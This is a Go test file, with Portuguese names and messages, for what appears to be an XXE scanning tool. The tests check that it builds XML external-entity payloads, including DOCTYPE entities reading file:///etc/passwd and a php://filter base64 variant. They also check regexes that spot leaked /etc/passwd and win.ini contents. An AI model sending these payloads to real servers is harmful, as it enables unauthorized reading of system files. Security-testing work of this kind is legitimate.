package main

import (
	"strings"
	"testing"
)

func TestAssinaturasArquivo(t *testing.T) {
	alvos := alvosPadrao()
	passwd := []byte("root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n")
	if !alvos[0].re.Match(passwd) {
		t.Error("regex de /etc/passwd não casou linha real")
	}
	win := []byte("; for 16-bit app support\r\n[fonts]\r\n[extensions]\r\n")
	if !alvos[1].re.Match(win) {
		t.Error("regex de win.ini não casou conteúdo real")
	}
	// não pode casar texto comum
	if alvos[0].re.Match([]byte("bem-vindo ao sistema")) {
		t.Error("falso positivo em /etc/passwd")
	}
}

func TestPayloadsTemplateUsuario(t *testing.T) {
	ps := payloadsInBand(`<pedido><nome>&XXE;</nome></pedido>`, "/etc/passwd")
	if len(ps) != 1 {
		t.Fatalf("template deve gerar 1 payload, veio %d", len(ps))
	}
	x := ps[0].xml
	if !strings.Contains(x, "<!DOCTYPE") || !strings.Contains(x, `SYSTEM "file:///etc/passwd"`) {
		t.Errorf("DOCTYPE/entidade ausente: %s", x)
	}
	if !strings.Contains(x, "&xxe;") || strings.Contains(x, "&XXE;") {
		t.Errorf("marcador não substituído: %s", x)
	}
	if !strings.Contains(x, "<pedido>") {
		t.Errorf("estrutura do usuário perdida: %s", x)
	}
}

func TestPayloadsGenericos(t *testing.T) {
	ps := payloadsInBand("", "/etc/passwd")
	if len(ps) < 3 {
		t.Fatalf("poucos envelopes genéricos: %d", len(ps))
	}
	temPHP := false
	for _, p := range ps {
		if !strings.Contains(p.xml, "<!DOCTYPE") || !strings.Contains(p.xml, "&xxe;") {
			t.Errorf("payload sem DOCTYPE/entidade: %s", p.xml)
		}
		if strings.Contains(p.rotulo, "php-filter") {
			temPHP = true
			if !strings.Contains(p.xml, "php://filter") {
				t.Errorf("php-filter sem wrapper: %s", p.xml)
			}
		}
	}
	if !temPHP {
		t.Error("faltou o payload php-filter")
	}
}

func TestFiltroLinhaNuncaVazia(t *testing.T) {
	// caminho terminando em separador não pode gerar âncora vazia (regex vazia
	// casaria qualquer resposta = falso-positivo em todo alvo).
	for _, arq := range []string{"/var/log/app/", `C:\dir\`, "/etc/passwd", "arquivo", "///"} {
		if got := filtroLinha(arq); got == "" {
			t.Errorf("filtroLinha(%q) devolveu string vazia", arq)
		}
	}
	if got := filtroLinha("/var/www/config.php"); got != "config.php" {
		t.Errorf("basename errado: %q", got)
	}
}

func TestPhpFilterMarcadoBase64(t *testing.T) {
	ps := payloadsInBand("", "/etc/passwd")
	for _, p := range ps {
		querB64 := strings.Contains(p.rotulo, "php-filter")
		if p.b64 != querB64 {
			t.Errorf("payload %q: b64=%v, esperado %v", p.rotulo, p.b64, querB64)
		}
	}
}

func TestDecodeBase64(t *testing.T) {
	// com padding
	if got := decodeBase64([]byte("cm9vdDp4OjA6MDo=")); string(got) != "root:x:0:0:" {
		t.Errorf("std c/ padding falhou: %q", got)
	}
	// sem padding (raw)
	if got := decodeBase64([]byte("cm9vdDp4OjA6MDo")); string(got) != "root:x:0:0:" {
		t.Errorf("raw s/ padding falhou: %q", got)
	}
	// lixo não-base64 não deve "decodificar" para algo que casa a assinatura
	if got := decodeBase64([]byte("@@@não-base64@@@")); got != nil {
		t.Errorf("decodeBase64 de lixo deveria ser nil, veio %q", got)
	}
}

func TestTemplateSubstituiTodosMarcadores(t *testing.T) {
	ps := payloadsInBand(`<a>&XXE;</a><b>&XXE;</b>`, "/etc/passwd")
	if len(ps) != 1 {
		t.Fatalf("template deve gerar 1 payload, veio %d", len(ps))
	}
	if strings.Contains(ps[0].xml, "&XXE;") {
		t.Errorf("sobrou marcador &XXE; não substituído: %s", ps[0].xml)
	}
	if n := strings.Count(ps[0].xml, "&xxe;"); n != 2 {
		t.Errorf("esperava 2 entidades &xxe;, veio %d: %s", n, ps[0].xml)
	}
}

func TestGaranteDoctype(t *testing.T) {
	out := garanteDoctype(`<?xml version="1.0"?><r>&xxe;</r>`, `<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`)
	if !strings.Contains(out, "?><!DOCTYPE") {
		t.Errorf("DOCTYPE não inserido após prolog: %s", out)
	}
	// sem prolog
	out2 := garanteDoctype(`<r>&xxe;</r>`, `<!DOCTYPE x>`)
	if !strings.HasPrefix(out2, `<?xml version="1.0"?><!DOCTYPE x>`) {
		t.Errorf("prolog+DOCTYPE não prefixado: %s", out2)
	}
}
